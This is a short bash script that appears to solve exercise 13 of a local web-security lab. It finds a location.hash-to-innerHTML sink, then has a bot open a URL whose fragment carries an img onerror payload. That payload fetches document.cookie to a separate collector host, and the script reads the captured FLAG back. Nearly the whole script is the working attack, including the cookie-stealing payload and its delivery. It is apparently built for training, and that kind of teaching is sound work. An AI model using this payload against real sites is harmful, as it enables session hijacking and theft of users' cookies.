#!/usr/bin/env bash
# 13 DOM XSS from a Kali terminal: grep the page's JS for the source->sink, put the payload in the #fragment.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s $T/dom/welcome | grep -oE '.{0,40}(location\.hash|innerHTML).{0,40}'
payload="<img src=x onerror=\"fetch('$A/collect?c='+encodeURIComponent(document.cookie))\">"
curl -s -G $T/bot/visit --data-urlencode demo=13 --data-urlencode "url=$T/dom/welcome#$(jq -rn --arg p "$payload" '$p|@uri')" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w13
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w13 | head -1)"
